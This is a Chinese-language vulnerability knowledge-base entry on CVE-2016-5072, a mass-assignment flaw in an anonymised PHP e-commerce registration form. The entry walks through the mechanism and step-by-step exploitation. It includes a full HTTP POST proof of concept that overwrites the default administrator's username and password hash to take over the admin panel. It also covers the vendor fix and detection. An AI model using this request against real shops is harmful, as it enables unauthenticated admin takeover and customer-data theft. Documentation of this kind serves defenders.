---
id: web-generic-auth-php-array-param-mass-assignment-admin-overwrite
title: PHP 电商注册 invadr 数组参数 mass assignment：提交 oxuser__ 前缀键覆盖用户表任意字段（含主键），改写默认管理员用户名/密码哈希接管后台（CVE-2016-5072）
type: scenario
domain: web
path: web/generic/auth
technique: php-register-array-mass-assignment-admin-record-overwrite
tags:
- web
- auth
- mass-assignment
- php
- register
- privilege-escalation
- admin-takeover
- cve-2016-5072
cve:
- CVE-2016-5072
severity: critical
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
affected_versions: 修复于 v4.8.12（原文比对 v4.8.11...v4.8.12）；原文测试版本为 5.2 CE 同步快照 p-176（原文标记）
verification:
  verified_by: verifier-V1439
  verified_at: '2026-12-20T20:18:35+08:00'
  notes: 已对照原文与 5 张图（02 正常注册、03 首次注入尝试、04 报错页、05 成功请求）核对：invadr 数组经 oxBase::assign/_setFieldData 写字段、invadr[oxuser__oxid]=oxdefaultadmin 覆盖默认管理员行、checkLogin 口令一致性校验与 oxpasssalt/相同哈希构造、成功请求四口令字段同哈希、v4.8.12 新增 cleanBillingAddress/cleanDeliveryAddress 以 array_diff_key 剔除 oxuser__oxid/oxid/oxuser__oxpoints/oxpoints/oxuser__oxboni/oxboni 均一致；产品名已匿名化为『某开源 PHP 电商系统』，仅保留 CVE-2016-5072 与技术标识；affected_versions 仅取原文明确表述（修复于 v4.8.12，原文比对 v4.8.11...v4.8.12；测试版本 5.2 CE 同步快照 p-176）
url: /docs/web/generic/auth/web-generic-auth-php-array-param-mass-assignment-admin-overwrite/
draft: false
kb_aliases:
- CVE-2016-5072
- invadr 数组覆盖 oxuser 字段
- PHP 数组参数 mass assignment
- 注册参数覆盖管理员密码哈希
- oxdefaultadmin 覆盖
- PHP ORM assign 批量赋值
---

## 一句话结论

某开源 PHP 电商系统的访客注册流程把 POST 的 `invadr[...]` 数组原样交给 ORM 的 `assign()`，数组键（`oxuser__<字段>`）直接映射成用户表字段并参与 UPDATE；攻击者无需登录，在注册请求里追加 `invadr[oxuser__oxid]=oxdefaultadmin`（默认管理员主键固定为 `oxdefaultadmin`）以及 `invadr[oxuser__oxusername]`、`invadr[oxuser__oxpassword]`、`invadr[oxuser__oxpasssalt]` 等键，就能把默认管理员的用户名与密码哈希改成自己设定的值，随后登录后台接管（CVE-2016-5072）。

## 原理

- **数组参数直达 ORM 赋值**：注册入口（`actcontrol=register&fnc=registeruser&cl=register`）用 `oxConfig::getParameter('invadr', true)` 取到 PHP 数组 `$aInvAdress`，传给用户对象的 `changeUserData()`。
- **assign 按数组键写字段**：`changeUserData()` 校验后调用 `$this->assign($aInvAddress)`；基类 `oxBase::assign($dbRecord)` 遍历数组逐项 `_setFieldData($sName, $sValue)`——键名即数据库字段名、值即字段值，没有字段白名单。用户表字段以 `oxuser__<列>` 命名。
- **主键可被覆盖**：`assign` 末尾用 `oxid` 字段值设置对象主键 `_sOXID`，因此 `invadr[oxuser__oxid]=oxdefaultadmin` 会把本次 `save()` 的更新目标切换到默认管理员。默认管理员的 oxid 是安装时固定的 `oxdefaultadmin`（其他用户为 `generateUID()` 的 MD5），可预测。
- **跨账户 Mass Assignment**：不仅覆盖当前注册用户的地址字段，只要能指定主键 `oxid`，就能覆盖任意账户的记录（原文明确称之为 Mass Assignment，类比旧版 Rails）。
- **校验绕过**：`checkValues()/checkLogin()` 在 `oxuser__oxusername` 被指定时会做口令一致性检查——请求中的 `invadr[oxuser__oxpassword]` 与 `user_password`（以及 `lgn_pwd`/`lgn_pwd2`）必须填同一个哈希值才能通过，攻击者自己构造盐（`invadr[oxuser__oxpasssalt]`）+哈希并把所有 password 字段填成同一值即可。
- **修复方式**：v4.8.12 新增 `cleanBillingAddress/cleanDeliveryAddress`，对 `invadr` 做 `array_change_key_case` 后用 `array_diff_key` 删除 `oxuser__oxid`/`oxid`/`oxuser__oxpoints`/`oxpoints`/`oxuser__oxboni`/`oxboni`。
- **危害**：未认证接管管理员（完全管理访问、客户数据与数据库，可进一步注入 PHP 代码/篡改店面），攻击者与受害者无需交互。

## 触发条件

- 受影响版本（修复于 v4.8.12；原测试为 5.2 CE 快照 p-176）。
- 开放访客注册（`cl=register&fnc=registeruser`），`invadr` 以数组形式从请求传入并被整体 `assign`。
- 用户表主键 `oxid` 可预测（默认管理员 `oxdefaultadmin`）。
- 无字段白名单/WAF 拦截数组中的 `oxid`、`password` 等键。

## 利用步骤

1. 访问注册页，正常填写注册信息并提交，在 Burp 中确认请求体含 `lgn_usr`、`lgn_pwd`、`lgn_pwd2` 与 `invadr[oxuser__oxfname]` 等数组参数。
2. 在 `invadr` 中追加 `invadr[oxuser__oxid]=oxdefaultadmin` 和新管理员邮箱 `invadr[oxuser__oxusername]=<attacker_email>`，观察 checkLogin 报密码相关校验错误。
3. 选定新密码哈希与盐，把 `lgn_pwd`、`lgn_pwd2`、`invadr[oxuser__oxpassword]`、`user_password` 全填为同一哈希，并加 `invadr[oxuser__oxpasssalt]=<salt>`。
4. 发送注册请求，`save()` 按 `oxid=oxdefaultadmin` 覆盖默认管理员行的用户名与密码哈希。
5. 用新用户名/密码登录 `/admin` 后台；数据库 `oxuser` 中 `oxid='oxdefaultadmin'` 行的 `oxusername` 已变为攻击者邮箱。

## PoC

```http
POST /index.php?lang=1& HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

stoken=<token>&lang=1&actcontrol=register&fnc=registeruser&cl=register&lgn_cook=0&option=3
&lgn_usr=attacker@example.com
&lgn_pwd=<hash>&lgn_pwd2=<hash>
&blnewssubscribed=0
&invadr[oxuser__oxsal]=MR&invadr[oxuser__oxfname]=PoC&invadr[oxuser__oxlname]=PoC
&invadr[oxuser__oxstreet]=PoC&invadr[oxuser__oxstreetnr]=123&invadr[oxuser__oxzip]=12345
&invadr[oxuser__oxcity]=PoC&invadr[oxuser__oxcountryid]=<countryid>&save=
&invadr[oxuser__oxid]=oxdefaultadmin
&invadr[oxuser__oxusername]=attacker@example.com
&invadr[oxuser__oxpasssalt]=<salt>
&invadr[oxuser__oxpassword]=<hash>
&user_password=<hash>
```

原文截图的成功请求即该形态：`lgn_pwd`、`lgn_pwd2`、`invadr[oxuser__oxpassword]`、`user_password` 填同一哈希；成功后 `select oxid, oxusername from oxuser where oxid='oxdefaultadmin'` 显示用户名已被改为攻击者邮箱，并可登录 `/admin`。

## 变体与关联

- 关联：[[web-generic-auth-register-insert-array-keys-role-admin]]（PHP 注册数组键拼 INSERT 列名的 mass assignment 提权）、[[web-generic-auth-user-create-role-mass-assignment-admin]]（API role 字段批量赋值）、[[web-java-framework-spring-requestbody-mass-assignment-privilege-escalation]]（Spring 版本）、[[web-generic-auth-phpyun-resume-update-once-idor-mass-assignment]]、[[web-generic-auth-jizhicms-userinfo-release-mass-assignment]]。
- 变体：凡 ORM 的 `assign()/fill()/fromArray()` 直接吃整个请求数组的实现，都可能按字段名批量赋值；把主键字段（id/oxid/uid）一起提交可跨记录覆盖任意用户。
- 边界：修复版本剔除 `oxid`/`oxuser__oxid` 等敏感键；字段名前缀被白名单限制、或对象不从请求整体赋值时失效。

## 检测与防御

- 修复：对请求数组做键白名单，或显式剔除主键/敏感键（v4.8.12 的 cleanBillingAddress/cleanDeliveryAddress 用 `array_diff_key` 删除 `oxuser__oxid`/`oxid`/`oxuser__oxpoints`/`oxpoints`/`oxuser__oxboni`/`oxboni`）；注册字段逐个显式取值而非整体 `assign`。
- 审计：搜索 `assign`/`fill`/`fromArray` 直接接收 `$_POST` 数组的位置；检查是否允许主键类字段进入赋值。
- 防御：默认管理员主键不要用可预测常量；注册接口限速；WAF 拦截数组键中的 `oxid`/`passsalt`/`oxpassword`。
- 检测：注册请求的 `invadr[...]` 中出现 `oxid`/`oxpassword`/`oxpasssalt` 键；数据库中默认管理员用户名或密码哈希被更新。
